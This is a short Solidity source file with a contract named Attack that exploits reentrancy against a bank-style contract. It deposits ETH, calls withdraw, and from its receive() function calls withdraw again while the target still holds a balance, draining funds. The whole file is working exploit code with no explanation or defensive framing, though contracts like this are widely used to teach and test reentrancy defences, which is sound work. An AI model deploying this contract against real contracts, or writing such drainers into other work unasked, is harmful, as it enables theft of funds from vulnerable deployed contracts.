// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

contract Attack {
    IBank public target;

    constructor(address _target) {
        require(_target != address(0), "Invalid target address");
        target = IBank(_target);
    }

    // Called when ETH is received
    receive() external payable {
        if (address(target).balance > 0) {
            target.withdraw(); // reentrancy
        }
    }

    function attack() external payable {
        require(msg.value > 0, "Send ETH to attack");
        target.deposit{value: msg.value}();
        target.withdraw();
    }
}
